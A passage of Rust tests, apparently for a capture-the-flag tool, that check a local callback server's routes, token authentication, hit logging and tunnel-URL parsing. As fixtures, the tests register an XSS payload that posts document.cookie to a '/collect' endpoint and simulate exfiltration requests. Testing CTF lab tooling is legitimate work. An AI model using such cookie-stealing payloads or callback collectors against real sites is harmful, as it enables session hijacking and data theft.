            if !hits.is_empty() {
                break;
            }
            tokio::time::sleep(Duration::from_millis(15)).await;
        }
        assert_eq!(hits.first().map(String::as_str), Some("GET /exfil?data=hello123"));

        lease.teardown().await;
        Ok(())
    }

    #[tokio::test]
    async fn programmable_callback_hub_registers_routes_polls_hits_and_enforces_auth()
    -> CtfResult<()> {
        let dir = tempdir().map_err(|e| CtfError::io("tempdir", e))?;
        let lease = LocalEnvLease::start_for_challenge(
            dir.path(),
            LocalEnvStartOptions {
                enable_oob_callback: true,
                public_callback_url: Some(String::from("https://demo.trycloudflare.com/")),
                remote_target_is_non_loopback: true,
                ..LocalEnvStartOptions::default()
            },
        )
        .await
        .ok_or_else(|| CtfError::internal("expected programmable callback lease"))?;

        assert_eq!(
            lease.public_callback_url(),
            Some("https://demo.trycloudflare.com")
        );
        assert_eq!(lease.callback_reachability(), Some("public_configured"));

        let port = lease
            .callback_port()
            .ok_or_else(|| CtfError::internal("expected port"))?;
        let token = lease
            .callback_control_token()
            .ok_or_else(|| CtfError::internal("expected token"))?;

        let unauth = send_raw_http(
            port,
            b"GET /_ctf/hits HTTP/1.1\r\nHost: 127.0.0.1\r\n\r\n",
        )
        .await?;
        assert!(unauth.contains("403 Forbidden"));

        let proxied_req = format!(
            "GET /_ctf/hits HTTP/1.1\r\nHost: 127.0.0.1\r\nX-CTF-Token: {token}\r\nX-Forwarded-For: 1.2.3.4\r\n\r\n"
        );
        let proxied = send_raw_http(port, proxied_req.as_bytes()).await?;
        assert!(proxied.contains("403 Forbidden"));

        let payload = "<script>fetch('/collect',{method:'POST',body:document.cookie})</script>";
        let reg_req = format!(
            "POST /_ctf/routes/xss.html HTTP/1.1\r\nHost: 127.0.0.1\r\nX-CTF-Token: {token}\r\nX-CTF-Content-Type: text/html; charset=utf-8\r\nContent-Length: {}\r\n\r\n{payload}",
            payload.len()
        );
        let reg_resp = send_raw_http(port, reg_req.as_bytes()).await?;
        assert!(reg_resp.contains("200 OK"));
        assert!(reg_resp.contains("/xss.html"));

        let served = send_raw_http(
            port,
            b"GET /xss.html HTTP/1.1\r\nHost: demo.trycloudflare.com\r\n\r\n",
        )
        .await?;
        assert!(served.contains("200 OK"));
        assert!(served.contains("Access-Control-Allow-Origin: *"));
        assert!(served.contains(payload));

        let exfil_body = "flag=x3c{demo_callback_cookie}";
        let exfil_req = format!(
            "POST /collect?src=bot HTTP/1.1\r\nHost: demo.trycloudflare.com\r\nContent-Length: {}\r\n\r\n{exfil_body}",
            exfil_body.len()
        );
        let exfil_resp = send_raw_http(port, exfil_req.as_bytes()).await?;
        assert!(exfil_resp.contains("200 OK"));

        let hits_req = format!(
            "GET /_ctf/hits?since=1 HTTP/1.1\r\nHost: 127.0.0.1\r\nX-CTF-Token: {token}\r\n\r\n"
        );
        let hits_resp = send_raw_http(port, hits_req.as_bytes()).await?;
        assert!(hits_resp.contains("200 OK"));
        assert!(hits_resp.contains("/collect"));
        assert!(hits_resp.contains("demo_callback_cookie"));

        let reset_req = format!(
            "POST /_ctf/reset HTTP/1.1\r\nHost: 127.0.0.1\r\nX-CTF-Token: {token}\r\n\r\n"
        );
        let reset_resp = send_raw_http(port, reset_req.as_bytes()).await?;
        assert!(reset_resp.contains("200 OK"));

        let empty_hits_req = format!(
            "GET /_ctf/hits HTTP/1.1\r\nHost: 127.0.0.1\r\nX-CTF-Token: {token}\r\n\r\n"
        );
        let empty_hits = send_raw_http(port, empty_hits_req.as_bytes()).await?;
        assert!(empty_hits.contains("\"hits\":[]"));

        lease.teardown().await;
        Ok(())
    }

    #[test]
    fn extract_trycloudflare_url_parses_banner_line() {
        let line = "2026-12-06T14:01:44Z INF |  https://improvement-phone-most-highlighted.trycloudflare.com  |";
        assert_eq!(
            extract_trycloudflare_url(line).as_deref(),
            Some("https://improvement-phone-most-highlighted.trycloudflare.com")
        );
        assert!(extract_trycloudflare_url("no tunnel url here").is_none());
    }
}
